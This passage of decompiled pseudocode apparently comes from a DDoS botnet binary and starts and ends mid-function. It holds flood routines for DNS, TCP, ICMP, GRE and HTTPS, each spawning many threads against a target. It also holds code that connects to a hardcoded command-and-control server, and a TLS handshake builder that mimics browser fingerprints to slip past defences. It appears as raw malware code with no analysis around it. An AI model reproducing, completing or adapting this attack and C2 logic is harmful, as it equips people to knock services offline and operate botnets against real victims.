    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_dns @ 000253c0 ----

void attack_dns(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + -0x2c0;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpflood @ 000254c4 ----

void attack_tcpflood(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x44d0;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpstorm @ 000255c8 ----

void attack_tcpstorm(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x5c;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_tcpbypass @ 000256cc ----

void attack_tcpbypass(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x2e34;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_icmp @ 000257d0 ----

void attack_icmp(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x3e0c;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_greip @ 000258d4 ----

void attack_greip(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x4880;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_httpskill @ 000259d8 ----

void attack_httpskill(void)

{
  dispatch_h2_attack();
  return;
}

// ---- attack_httpspost @ 000259f8 ----

void attack_httpspost(void)

{
  dispatch_h2_attack();
  return;
}

// ---- attack_httpsbypass @ 00025a18 ----

void attack_httpsbypass(int param_1,int param_2,uint param_3)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined4 uVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined1 auStack_738 [256];
  undefined1 auStack_638 [512];
  undefined1 auStack_438 [64];
  int local_3f8;
  longlong local_3f0;
  undefined4 local_3e8;
  undefined1 auStack_3e4 [508];
  undefined4 local_1e8;
  undefined1 auStack_1e4 [252];
  undefined4 local_e8 [32];
  undefined4 auStack_68 [16];
  
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_1e8 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_1e4,0,0xfc);
  local_3e8 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_3e4,0,0x1fc);
  iVar3 = (*(code *)PTR_strncmp_0008ff48)
                    (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
  if (iVar3 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar2 = false;
  }
  else {
    iVar3 = (*(code *)PTR_strncmp_0008ff48)
                      (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
    bVar1 = iVar3 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar2 = true;
  }
  puVar4 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x2f);
  puVar5 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 == (undefined *)0x0) {
      util_strcpy(&local_1e8,param_1);
      if (((param_2 == 0) && (param_2 = 0x50, bVar1)) && (bVar2)) {
        param_2 = 0x1bb;
      }
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
      goto LAB_00025ba4;
    }
  }
  else if ((puVar4 == (undefined *)0x0) || (puVar5 < puVar4)) {
    iVar3 = (int)puVar5 - param_1;
    if (0xff < iVar3) {
      iVar3 = 0xff;
    }
    (*(code *)PTR_memcpy_0008ffd4)(&local_1e8,param_1,iVar3);
    auStack_1e4[iVar3 + -4] = 0;
    iVar3 = (*(code *)PTR_atoi_0008ff8c)(puVar5 + 1);
    if (((iVar3 < 1) && (iVar3 = param_2, param_2 == 0)) && (iVar3 = 0x1bb, !bVar2)) {
      iVar3 = 0x50;
    }
    param_2 = iVar3;
    if (puVar4 == (undefined *)0x0) {
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
    }
    goto LAB_00025ba4;
  }
  iVar3 = (int)puVar4 - param_1;
  if (0xff < iVar3) {
    iVar3 = 0xff;
  }
  (*(code *)PTR_memcpy_0008ffd4)(&local_1e8,param_1,iVar3);
  auStack_1e4[iVar3 + -4] = 0;
  if ((param_2 == 0) && (param_2 = 0x1bb, !bVar2)) {
    param_2 = 0x50;
  }
LAB_00025ba4:
  util_strcpy(&local_3e8,puVar4);
  iVar3 = resolv_lookup_fast(&local_1e8);
  if (iVar3 != 0) {
    uVar6 = (*(code *)PTR_inet_ntoa_000900a8)(iVar3);
    util_strcpy(auStack_68,uVar6);
    util_strcpy(auStack_738,&local_1e8);
    util_strcpy(auStack_638,&local_3e8);
    util_strcpy(auStack_438,auStack_68);
    local_3f8 = param_2;
    local_3f0 = (*(code *)PTR___time64_0008ff40)(0);
    local_3f0 = local_3f0 + (ulonglong)param_3;
    puVar7 = local_e8;
    puVar4 = PTR_LAB_0008feb0 + 0x1884;
    puVar8 = puVar7;
    do {
      puVar9 = puVar8 + 1;
      (*(code *)PTR_pthread_create_000900b4)(puVar8,0,puVar4,auStack_738);
      puVar8 = puVar9;
    } while (auStack_68 != puVar9);
    do {
      uVar6 = *puVar7;
      puVar7 = puVar7 + 1;
      (*(code *)PTR_pthread_join_000900bc)(uVar6,0);
    } while (auStack_68 != puVar7);
  }
  return;
}

// ---- resolve_cnc_address @ 00025dc8 ----

undefined4 resolve_cnc_address(undefined2 *param_1)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined2 uVar4;
  undefined4 uVar3;
  
  puVar1 = PTR_htons_0008ff00;
  if (param_1 != (undefined2 *)0x0) {
    *param_1 = 2;
    uVar4 = (*(code *)puVar1)(0x1a6f);
    puVar2 = PTR_c2_server_ip_00090108;
    puVar1 = PTR_inet_addr_0009000c;
    param_1[1] = uVar4;
    uVar3 = (*(code *)puVar1)(puVar2);
    *(undefined4 *)(param_1 + 2) = uVar3;
    return 0;
  }
  return 0xffffffff;
}

// ---- connect_to_cnc @ 00025e3c ----

int connect_to_cnc(void)

{
  int __fd;
  int iVar1;
  sockaddr sStack_20;
  sockaddr *local_10;
  
  __fd = (*(code *)PTR_socket_0008fefc)(2,2,0);
  local_10 = &sStack_20;
  if (-1 < __fd) {
    resolve_cnc_address(local_10);
    iVar1 = connect(__fd,local_10,0x10);
    if (-1 < iVar1) {
      return __fd;
    }
    (*(code *)PTR_close_0008fecc)(__fd);
  }
  return -1;
}

// ---- tls_connect @ 00029dfc ----
int * tls_connect(char *param_1,char *param_2,uint16_t param_3,int param_4,int param_5)

{
  char cVar1;
  short sVar2;
  ushort uVar3;
  bool bVar4;
  undefined *puVar5;
  int iVar6;
  int iVar7;
  undefined2 uVar16;
  int iVar8;
  code *pcVar9;
  code *pcVar10;
  code *pcVar11;
  short *psVar12;
  undefined4 *puVar13;
  uint uVar14;
  int *piVar15;
  byte bVar17;
  int iVar18;
  short *psVar19;
  uint uVar20;
  char *pcVar21;
  undefined1 *puVar22;
  undefined4 uVar23;
  byte *pbVar24;
  int iVar25;
  uint uVar26;
  undefined2 *puVar27;
  code *pcVar28;
  uint uVar29;
  uint uVar30;
  code *pcVar31;
  code *pcVar32;
  uint uVar33;
  int iVar34;
  char acStackY_147f0 [16];
  undefined4 uStack_147b8;
  char cStack_147b4;
  short sStack_147b3;
  char cStack_147b1;
  undefined4 uStack_147b0;
  undefined4 uStack_147ac;
  undefined4 uStack_147a8;
  undefined4 uStack_147a4;
  undefined4 uStack_147a0;
  undefined4 uStack_1479c;
  int aiStack_10098 [11832];
  undefined4 local_47b8;
  undefined4 local_47b4;
  undefined1 local_47b0;
  char local_47af [29];
  byte local_4792;
  ushort uStack_4791;
  undefined1 auStack_478e [8150];
  undefined2 local_27b8;
  undefined2 local_27b6;
  undefined1 auStack_27b4 [4096];
  undefined2 local_17b4;
  char acStack_17b2 [7];
  undefined1 auStack_17ab [25];
  undefined1 local_1792;
  undefined1 auStack_1791 [4061];
  undefined4 local_7b4;
  undefined1 auStack_7b0 [256];
  undefined4 local_6b0;
  undefined4 local_6ac;
  undefined4 local_6a8;
  undefined4 local_6a4;
  undefined4 local_6a0;
  undefined4 local_69c;
  undefined4 local_698;
  undefined4 local_694;
  undefined4 local_5e0;
  undefined1 auStack_5dc [32];
  undefined1 local_5bc;
  undefined1 auStack_510 [112];
  undefined1 auStack_4a0 [4];
  undefined2 auStack_49c [4];
  undefined1 auStack_494 [84];
  undefined2 local_440;
  undefined1 local_43e;
  undefined1 local_43d;
  undefined1 local_43c;
  undefined1 auStack_43b [59];
  undefined4 local_400;
  undefined4 local_3fc;
  undefined4 local_3f8;
  undefined1 auStack_3e0 [32];
  undefined1 auStack_3c0 [32];
  undefined1 auStack_3a0 [32];
  undefined1 auStack_380 [48];
  undefined1 auStack_350 [48];
  undefined4 local_320;
  undefined1 local_31c;
  undefined1 auStack_31b [35];
  undefined1 auStack_2f8 [32];
  undefined1 auStack_2d8 [32];
  byte local_2b8 [31];
  byte local_299;
  undefined1 auStack_298 [32];
  undefined1 auStack_278 [32];
  undefined1 auStack_258 [32];
  undefined1 auStack_238 [32];
  undefined4 local_218;
  undefined4 local_214;
  undefined4 local_210;
  undefined4 local_20c;
  undefined4 local_208;
  undefined4 local_204;
  undefined4 local_200;
  undefined4 local_1fc;
  undefined4 local_1f8;
  undefined1 local_1f4;
  undefined1 auStack_1f3 [27];
  undefined4 local_1d8;
  undefined4 local_1d4;
  undefined4 local_1d0;
  undefined4 local_1b8;
  undefined4 local_1b4;
  undefined4 local_1b0;
  undefined4 local_198;
  undefined4 local_194;
  undefined4 local_190;
  undefined4 local_18c;
  undefined4 local_188;
  undefined4 local_184;
  undefined4 local_180;
  undefined4 local_17c;
  undefined1 auStack_178 [32];
  undefined1 auStack_158 [32];
  undefined1 auStack_138 [32];
  undefined4 local_118;
  undefined4 local_114;
  undefined4 local_110;
  undefined4 local_10c;
  undefined4 local_108;
  undefined4 local_104;
  undefined4 local_100;
  undefined4 local_fc;
  byte local_f8 [31];
  byte local_d9;
  sockaddr local_d8;
  int local_c8;
  int local_c4;
  int local_c0;
  int local_bc;
  undefined4 local_b8;
  undefined4 local_b4;
  undefined4 local_b0;
  undefined4 local_ac;
  undefined4 local_a8;
  undefined4 local_a4;
  int local_a0;
  int local_9c;
  undefined4 local_94;
  undefined4 local_90;
  code *local_8c;
  uint local_88 [2];
  undefined1 local_80;
  byte local_7f;
  byte local_7e [2];
  undefined1 local_7c [4];
  code *local_78;
  code *local_74;
  code *local_70;
  code *local_6c;
  code *local_68;
  code *local_64;
  code *local_60;
  code *local_5c;
  undefined4 *local_58;
  undefined *local_54;
  undefined *local_50;
  code *local_4c;
  code *local_48;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_38;
  int local_34;
  
  iVar6 = socket(2,2,0);
  if (iVar6 < 0) {
    return (int *)0x0;
  }
  local_c4 = param_4 / 1000;
  local_78 = (code *)&local_c8;
  local_c8 = local_c4 >> 0x1f;
  local_bc = (param_4 % 1000) * 1000;
  local_c0 = local_bc >> 0x1f;
  setsockopt(iVar6,0xffff,0x43,local_78,0x10);
  setsockopt(iVar6,0xffff,0x42,local_78,0x10);
  local_88[1] = 1;
  setsockopt(iVar6,6,1,local_88 + 1,4);
  local_d8.sa_data[2] = '\0';
  local_d8.sa_data[3] = '\0';
  local_d8.sa_data[4] = '\0';
  local_d8.sa_data[5] = '\0';
  local_d8.sa_data[6] = '\0';
  local_d8.sa_data[7] = '\0';
  local_d8.sa_data[8] = '\0';
  local_d8.sa_data[9] = '\0';
  local_d8.sa_data[10] = '\0';
  local_d8.sa_data[0xb] = '\0';
  local_d8.sa_data[0xc] = '\0';
  local_d8.sa_data[0xd] = '\0';
  local_d8.sa_data[0] = '\0';
  local_d8.sa_data[1] = '\0';
  local_d8.sa_family = 2;
  local_d8.sa_data._0_2_ = htons(param_3);
  local_d8.sa_data._2_4_ = inet_addr(param_1);
  iVar7 = connect(iVar6,&local_d8,0x10);
  if (-1 < iVar7) {
    local_74 = (code *)local_f8;
    local_78 = (code *)(PTR_LAB_00090124 + -0x7310);
    (*local_78)(local_74,0x20);
    local_f8[0] = local_f8[0] & 0xf8;
    local_d9 = local_d9 & 0x7f | 0x40;
    local_118 = 0x9000000;
    local_114 = 0;
    local_110 = 0;
    local_10c = 0;
    local_108 = 0;
    local_104 = 0;
    local_100 = 0;
    local_fc = 0;
    curve25519_dharith(local_74,auStack_138,&local_118);
    local_7b4 = 0;
    (*(code *)PTR_memset_0008fea8)(auStack_7b0,0,0xfc);
    uVar30 = 0;
    if ((param_2 != (char *)0x0) && (*param_2 != '\0')) {
      iVar7 = (*(code *)PTR_strncmp_0008ff48)
                        (param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
      if (iVar7 == 0) {
        param_2 = param_2 + 8;
      }
      else {
        iVar7 = (*(code *)PTR_strncmp_0008ff48)
                          (param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
        if (iVar7 == 0) {
          param_2 = param_2 + 7;
        }
      }
      iVar7 = (*(code *)PTR_strchr_00090018)(param_2,0x2f);
      if (iVar7 == 0) {
        uVar30 = (*(code *)PTR_strlen_0008ff0c)(param_2);
      }
      else {
        uVar30 = iVar7 - (int)param_2;
      }
      if (0xff < uVar30) {
        uVar30 = 0xff;
      }
      (*(code *)PTR_memcpy_0008ffd4)(&local_7b4,param_2,uVar30);
    }
    (*local_78)(local_7e,1);
    uVar33 = (uint)local_7e[0] % 6;
    local_7e[0] = (byte)uVar33;
    (*local_78)(auStack_158,0x20);
    (*local_78)(&local_7f,1);
    iVar7 = 0;
    if (((local_7f & 3) != 0) && (iVar7 = 0x10, (local_7f & 3) != 1)) {
      iVar7 = 0x20;
    }
    (*local_78)(auStack_178,iVar7);
    uVar16 = pick_grease();
    local_6c = (code *)pick_grease();
    local_54 = (undefined *)pick_grease();
    local_50 = (undefined *)pick_grease();
    local_4c = (code *)pick_grease();
    local_17b4 = 0x303;
    (*(code *)PTR_memcpy_0008ffd4)(acStack_17b2,auStack_158,0x20);
    local_1792 = (undefined1)iVar7;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_1791,auStack_178,iVar7);
    puVar5 = PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120;
    iVar18 = iVar7 + 0x25;
    if (*(int *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + uVar33 * 0x10c + 0x7e7c) != 0) {
      auStack_1791[iVar7 + 2] = (char)((ushort)uVar16 >> 8);
      iVar18 = iVar7 + 0x27;
      auStack_1791[iVar7 + 3] = (char)uVar16;
    }
    iVar34 = uVar33 * 0x10c;
    iVar25 = 0;
    local_5c = (code *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7dc4);
    iVar8 = *(int *)(local_5c + 0x2c);
    pcVar21 = acStack_17b2 + iVar18 + -2;
    puVar27 = (undefined2 *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7dc4);
    while (bVar4 = iVar25 < iVar8, iVar25 = iVar25 + 1, bVar4) {
      uVar16 = *puVar27;
      *pcVar21 = (char)((ushort)uVar16 >> 8);
      pcVar21[1] = (char)uVar16;
      puVar27 = puVar27 + 1;
      pcVar21 = pcVar21 + 2;
    }
    if (iVar8 < 0) {
      iVar8 = 0;
    }
    iVar8 = iVar8 * 2;
    local_58 = (undefined4 *)(iVar18 + iVar8);
    local_34 = iVar8 + 2 + iVar18;
    iVar25 = ((iVar18 + iVar8) - (iVar7 + 0x23)) + -2;
    auStack_1791[iVar7] = (char)((uint)iVar25 >> 8);
    auStack_1791[iVar7 + 1] = (char)iVar25;
    acStack_17b2[iVar18 + iVar8 + -2] = '\x01';
    *(undefined1 *)((int)&uStack_147b8 + (int)&__DT_SYMTAB[0x1c7].st_name + iVar8 + iVar18 + 1) = 0;
    local_68 = (code *)((int)local_58 + 4);
    pcVar9 = *(code **)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + uVar33 * 0x10c + 0x7e1c);
    local_74 = pcVar9;
    (*(code *)PTR_memcpy_0008ffd4)
              (&uStack_147b8,PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 + iVar34 + 0x7df4,
               (int)pcVar9 * 2);
    (*local_78)(&local_47b8,local_74);
    local_64 = local_74 + -1;
    psVar19 = (short *)&uStack_147b8;
    for (pcVar10 = (code *)0x0; (int)pcVar10 < (int)local_74; pcVar10 = pcVar10 + 1) {
      sVar2 = *psVar19;
      psVar19 = psVar19 + 1;
      if (sVar2 == 0x15) {
        if (local_64 != pcVar10) {
          psVar19 = (short *)((int)&uStack_147b8 + local_64 * 2);
          sVar2 = *psVar19;
          *psVar19 = 0x15;
          *(short *)((int)&uStack_147b8 + pcVar10 * 2) = sVar2;
        }
        break;
      }
    }
    psVar19 = (short *)((int)&uStack_147b8 + pcVar9 * 2);
    for (pcVar10 = local_74 + -2; 0 < (int)pcVar10; pcVar10 = pcVar10 + -1) {
      if (pcVar10 + 1 == (code *)0x0) {
        trap(0x1c00);
      }
      sVar2 = psVar19[-2];
      psVar12 = (short *)((int)&uStack_147b8 +
                         ((int)(uint)(byte)*(code *)((int)&local_47b8 + (int)pcVar10) %
                         (int)(pcVar10 + 1)) * 2);
      psVar19[-2] = *psVar12;
      *psVar12 = sVar2;
      psVar19 = psVar19 + -1;
    }
    local_60 = (code *)((uint)local_6c >> 8 & 0xff);
    local_38 = (uint)local_4c >> 8 & 0xff;
    local_3c = (uint)local_50 >> 8 & 0xff;
    local_44 = ((uVar30 & 0xffff) + 5 & 0xffff) >> 8;
    local_40 = ((uVar30 & 0xffff) + 3 & 0xffff) >> 8;
    local_48 = (code *)((uint)local_54 >> 8 & 0xff);
    pcVar9 = local_68;
    for (local_70 = (code *)0x0; (int)local_70 < (int)local_74; local_70 = local_70 + 1) {
      uVar3 = *(ushort *)((int)&uStack_147b8 + (int)local_70 * 2);
      pcVar10 = pcVar9;
      if (uVar3 == 0xaa) {
        if (local_70 == (code *)0x0) {
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e8c) != 0) goto LAB_0002b010;
          if (local_64 != (code *)0x0) goto LAB_0002b0d0;
LAB_0002b064:
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e90) == 0) goto LAB_0002b0f4;
          *(code *)((int)&local_17b4 + (int)pcVar9) = SUB41(local_48,0);
          pcVar21 = "1";
        }
        else {
          if (local_64 == local_70) goto LAB_0002b064;
LAB_0002b0f4:
          if (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e8c) == 0) goto LAB_0002b0d0;
LAB_0002b010:
          *(code *)((int)&local_17b4 + (int)pcVar9) = SUB41(local_60,0);
          pcVar21 = "kworker_u_0";
        }
        pcVar9[(int)&local_17b4 + 1] = SUB41(*(undefined4 *)(acStackY_147f0 + (int)pcVar21),0);
        acStack_17b2[(int)pcVar9] = '\0';
LAB_0002b0b8:
        pcVar31 = pcVar9 + 4;
        (acStack_17b2 + 1)[(int)pcVar9] = '\x01';
        pcVar10 = pcVar9 + 5;
LAB_0002b0c4:
        *(code *)((int)&local_17b4 + (int)pcVar31) = (code)0x0;
      }
      else {
        if (uVar3 == 0) {
          if (uVar30 != 0) {
            acStack_17b2[(int)pcVar9] = (char)local_44;
            cVar1 = (char)uVar30;
            (acStack_17b2 + 1)[(int)pcVar9] = cVar1 + '\x05';
            (acStack_17b2 + 3)[(int)pcVar9] = cVar1 + '\x03';
            (acStack_17b2 + 6)[(int)pcVar9] = cVar1;
            *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0x0;
            pcVar9[(int)&local_17b4 + 1] = (code)0x0;
            (acStack_17b2 + 2)[(int)pcVar9] = (char)local_40;
            (acStack_17b2 + 4)[(int)pcVar9] = '\0';
            (acStack_17b2 + 5)[(int)pcVar9] = '\0';
            (*(code *)PTR_memcpy_0008ffd4)
                      ((code *)((int)&local_17b4 + (int)(pcVar9 + 9)),&local_7b4,uVar30);
            pcVar10 = pcVar9 + 9 + uVar30;
          }
          goto LAB_0002b0d0;
        }
        if (0x33 < uVar3) {
          if (uVar3 == 0x44cd) {
            if (param_5 == 0) {
              uVar16 = *(undefined2 *)(puVar5 + uVar33 * 0x10c + 0x7e60);
              pcVar9[(int)&local_17b4 + 1] = SUB21(uVar16,0);
              (acStack_17b2 + 1)[(int)pcVar9] = '\x03';
              *(code *)((int)&local_17b4 + (int)pcVar9) = SUB21((ushort)uVar16 >> 8,0);
              (acStack_17b2 + 2)[(int)pcVar9] = '\x02';
              acStack_17b2[(int)pcVar9] = '\0';
              (acStack_17b2 + 3)[(int)pcVar9] = 'h';
              pcVar10 = pcVar9 + 7;
              (acStack_17b2 + 4)[(int)pcVar9] = '2';
            }
            goto LAB_0002b0d0;
          }
          if (uVar3 != 0xff01) {
            if ((uVar3 == 0xfe) && (*(int *)(puVar5 + uVar33 * 0x10c + 0x7e64) != 0)) {
              *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0xfe;
              pcVar9[(int)&local_17b4 + 1] = (code)0xd;
              (acStack_17b2 + 1)[(int)pcVar9] = '\x15';
              (acStack_17b2 + 4)[(int)pcVar9] = '\x01';
              acStack_17b2[(int)pcVar9] = '\0';
              (acStack_17b2 + 2)[(int)pcVar9] = '\0';
              (acStack_17b2 + 3)[(int)pcVar9] = '\0';
              (acStack_17b2 + 5)[(int)pcVar9] = '\0';
              (acStack_17b2 + 6)[(int)pcVar9] = '\0';
              (*local_78)((code *)((int)&local_17b4 + (int)(pcVar9 + 9)),0x10);
              pcVar10 = pcVar9 + 0x19;
            }
            goto LAB_0002b0d0;
          }
          *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0xff;
          pcVar9[(int)&local_17b4 + 1] = (code)0x1;
          acStack_17b2[(int)pcVar9] = '\0';
          goto LAB_0002b0b8;
        }
        if (uVar3 < 10) {
          if (uVar3 != 5) goto LAB_0002b0d0;
          pcVar9[(int)&local_17b4 + 1] = (code)0x5;
          (acStack_17b2 + 1)[(int)pcVar9] = '\x05';
          (acStack_17b2 + 2)[(int)pcVar9] = '\x01';
          pcVar31 = pcVar9 + 8;
          *(code *)((int)&local_17b4 + (int)pcVar9) = (code)0x0;
          acStack_17b2[(int)pcVar9] = '\0';
          (acStack_17b2 + 3)[(int)pcVar9] = '\0';
          (acStack_17b2 + 4)[(int)pcVar9] = '\0';
          (acStack_17b2 + 5)[(int)pcVar9] = '\0';
          pcVar10 = pcVar9 + 9;
          goto LAB_0002b0c4;
        }
        if ((ushort)(uVar3 - 10) < 0x2a) {
          piVar15 = (int *)(*(code *)(self_path +
                                     *(int *)(PTR_s_AppleWebKit_537_36__KHTML__like_G_00090120 +
                                             (uint)(ushort)(uVar3 - 10) * 4 + 0x7cfc) + 0xbe8))();
          return piVar15;
        }
      }
LAB_0002b0d0:
      pcVar9 = pcVar10;
    }
    acStack_17b2[local_34 + -2] = (char)((uint)((int)pcVar9 - (int)local_68) >> 8);
    (acStack_17b2 + 1)[(int)local_58] = (char)((int)pcVar9 - (int)local_68);
    pcVar10 = (code *)0xffffffff;
    if (pcVar9 < (code *)0x1001) {
      pcVar10 = pcVar9;
    }
    local_27b6 = SUB42(pcVar10,0);
    local_27b8 = 0x100;
    (*(code *)PTR_memcpy_0008ffd4)(auStack_27b4,&local_17b4,pcVar10);
    local_5c = (code *)(PTR_LAB_00090124 + -0x73c0);
    iVar7 = (*local_5c)(iVar6,0x16,&local_27b8,pcVar10 + 4);
    if (-1 < iVar7) {
      local_6c = (code *)(PTR_LAB_0008feb0 + 0x6930);
      (*local_6c)(auStack_510);
      local_74 = (code *)(PTR_LAB_0008feb0 + 0x69a8);
      (*local_74)();
      local_60 = (code *)(PTR_LAB_00090124 + -0x7740);
      iVar7 = (*local_60)(iVar6,&local_80,&local_47b8,local_88);
      uVar30 = local_88[0];
      if ((((-1 < iVar7) && (local_80 != (code)0x15)) && (local_80 == (code)0x16)) &&
         ((((*local_74)(auStack_510,&local_47b8,local_88[0]), 3 < uVar30 &&
           (local_47b8._0_1_ == (code)0x2)) && (local_47b4._0_2_ == 0x303)))) {
        uVar33 = (uint)local_4792;
        local_78 = (code *)(uint)*(ushort *)((int)&uStack_4791 + uVar33);
